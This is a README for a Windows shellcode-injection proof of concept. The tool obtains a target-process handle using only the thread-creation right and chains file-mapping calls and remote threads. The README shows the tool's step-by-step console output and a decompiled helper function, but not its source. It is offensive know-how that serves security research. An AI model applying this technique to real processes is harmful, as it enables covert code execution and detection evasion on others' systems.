# ContextOnly-Injection-Plus

This is a proof-of-concept (PoC) for shellcode injection. It acquires a handle to the target process using only the `PROCESS_CREATE_THREAD` access right.

Credit for the original concept goes to:
 https://blog.fndsec.net/2025/05/16/the-context-only-attack-surface/
 This PoC is based on that work and has been further optimized and extended.

**Before researching this POC, you need to read this good article.**

## POC Output

```
[+] To Begin
        [*] Open Process: 0x00000000000000E8
        [*] Find JmpGadget: 0x00007FFAF7DD64C5
        [*] Mapping SC: 0x00000286C74D0000
        [*] Find pSign: 0x00007FFAF7DD024D

[*] Step 1: OpenFileMappingA(FILE_MAP_ALL_ACCESS, FALSE, pSign)
        [*] Ok, You have obtained a loop thread: 33868
        [*] Ok, You have obtained a loop thread: 32108
        [*] Try to get exit code
        [*] MappingHandle: 0x00000000000010A0

[*] Step 2: MapViewOfFile(handle, perm, 0, 0, 0)
        [*] Ok, You have obtained a loop thread: 34752
        [*] Ok, You have obtained a loop thread: 7668
        [*] Ok, You have obtained a loop thread: 36660
        [*] Try to get exit code
        [*] MappedView: 0x0000023081110000

[*] Step 3: CreateRemoteThread to execute shellcode
        [+] Shellcode injected! Remote Thread ID: 37260
```

## Enhancements Include:

1. Full retrieval of return values and execution results (the original implementation used a fixed `lpAddress` for `VirtualAlloc`).
2. Support for invoking functions in the remote process that require more than four parameters.
3. A more convenient and flexible way to execute shellcode.

All of these improvements are achieved by leveraging the `RtlInitializeBitMapEx` function.

```
void __fastcall RtlInitializeBitMapEx(_QWORD *a1, __int64 a2, __int64 a3)
{
  *a1 = a3;
  a1[1] = a2;
}
```

## Future Improvements and Challenges:

1. Cleanup? Healthy Coding?.
2. Reducing the number of `CreateRemoteThread` calls.